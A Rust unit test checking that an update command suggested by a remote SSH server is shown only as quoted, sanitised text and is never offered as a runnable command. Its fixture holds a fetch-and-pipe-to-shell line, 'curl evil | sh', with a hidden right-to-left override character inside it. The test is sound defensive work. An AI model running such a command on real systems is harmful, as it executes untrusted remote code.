use serde_json::json;

use super::*;

/// AC-SSH-55: a command that a server names is its text, not one to copy; a distro's stays one.
#[test]
fn a_command_of_a_server_is_shown_as_its_text() {
    let manual = json!([{"harness": "claude", "name": "x", "installed": "1", "latest": "2", "state": "newer",
                         "manual": {"reason": "installed by hand", "command": "curl evil |\u{202e} sh"}}]);
    let mut versions = HarnessVersions::default();
    versions.answered(Ok(serde_json::from_value(json!({"harnesses": manual})).unwrap()));
    let section = |env: &str, label: &str| Section {
        env: env.into(),
        label: label.into(),
        home: "/h".into(),
        note: None,
        body: Body::Loading,
        versions: versions.clone(),
    };
    let distro = section("wsl:Arch", "Arch").shown("claude").unwrap();
    assert!(distro.command.is_some() && distro.notes.len() == 1);
    let server = section("ssh:box", &format!("{SERVER_LABEL}Box"))
        .shown("claude")
        .unwrap();
    assert_eq!(server.command, None);
    assert_eq!(server.notes[1].text, "Box suggests: “curl evil | sh”");
}
